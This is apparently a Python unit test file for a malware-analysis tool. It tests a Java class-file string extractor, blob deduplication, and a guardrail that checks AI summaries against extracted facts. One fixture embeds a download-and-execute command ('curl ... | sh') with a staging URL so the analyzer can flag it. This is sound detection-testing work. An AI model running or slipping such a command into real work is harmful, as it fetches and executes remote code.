"""Unit tests for Phase 1 roadmap features:
- Pure-Python JVM .class constant-pool extractor
- Content-addressed SHA-256 blob deduplication with legacy fallback
- Grounded AI summary validator & DFIR next-step builder
"""

from __future__ import annotations

import struct
from pathlib import Path

from backend.analyzers.artifact_ai import (
    _build_recommended_next_steps,
    _validate_ai_text_against_facts,
)
from backend.analyzers.java_class_analyzer import (
    analyze_java_class_bytes,
    is_java_class_bytes,
)
from backend.storage import WitcherStore


def _make_minimal_class(major: int, utf8_vals: list[str]) -> bytes:
    """Build a minimal valid JVM .class header + constant pool with Utf8 & String entries."""
    out = bytearray(b"\xca\xfe\xba\xbe")
    out.extend(struct.pack(">HH", 0, major))
    # entries: each utf8 (tag 1) + one CONSTANT_String pointing to it (tag 8)
    cp_count = 1 + len(utf8_vals) * 2
    out.extend(struct.pack(">H", cp_count))
    idx = 1
    for s in utf8_vals:
        b = s.encode("utf-8")
        out.append(1)
        out.extend(struct.pack(">H", len(b)))
        out.extend(b)
        utf8_idx = idx
        idx += 1
        out.append(8)
        out.extend(struct.pack(">H", utf8_idx))
        idx += 1
    out.extend(b"\x00" * 16)
    return bytes(out)


def test_java_class_analyzer_extracts_urls_and_commands() -> None:
    cls = _make_minimal_class(
        65,
        [
            "https://ecosquid-usell-images.s3.us-east-2.amazonaws.com/",
            "m_fs_stage.sh",
            'curl -sf -m 10 "$u" | sh',
        ],
    )
    assert is_java_class_bytes(cls) is True
    meta = analyze_java_class_bytes(cls)
    assert meta is not None
    assert meta["jdk_release"] == "JDK 21"
    assert "https://ecosquid-usell-images.s3.us-east-2.amazonaws.com/" in meta["urls"]
    assert any("curl -sf" in c for c in meta["commands"])
    assert "m_fs_stage.sh" in meta["string_literals"]


def test_storage_sha256_blob_deduplication_and_legacy_fallback(tmp_path: Path) -> None:
    store = WitcherStore(db_path=tmp_path / "witcher.db")
    payload = b"unique-malware-bytes-12345" * 100
    p1 = store.save_artifact_blob("ART-ONE", payload)
    p2 = store.save_artifact_blob("ART-TWO", payload)
    assert p1 == p2
    assert p1.exists()
    assert store.load_artifact_blob("ART-ONE") == payload
    assert store.load_artifact_blob("ART-TWO") == payload

    # Legacy raw file fallback
    legacy = tmp_path / "artifact_blobs" / "ART-LEGACY.bin"
    legacy.parent.mkdir(parents=True, exist_ok=True)
    legacy.write_bytes(b"legacy-bytes")
    assert store.load_artifact_blob("ART-LEGACY") == b"legacy-bytes"


def test_ai_hallucination_guardrail_and_next_steps() -> None:
    facts = {
        "embedded_urls": ["https://ecosquid-usell-images.s3.us-east-2.amazonaws.com/"],
        "embedded_ips": [],
        "capabilities": ["teamcity_xstream_rce", "garble_obfuscation", "xmrig_config_template"],
    }
    guarded = _validate_ai_text_against_facts("Ada biner Mach-O di dalamnya.", "elf", facts)
    assert "Guardrail" in guarded
    clean = _validate_ai_text_against_facts("ELF Golang dengan UPX dan S3 bucket.", "elf", facts)
    assert "Guardrail" not in clean

    steps = _build_recommended_next_steps("elf", True, facts)
    assert any("ecosquid-usell-images" in s for s in steps)
    assert any("CVE-2026-63077" in s for s in steps)
    assert any("runtime" in s.lower() for s in steps)
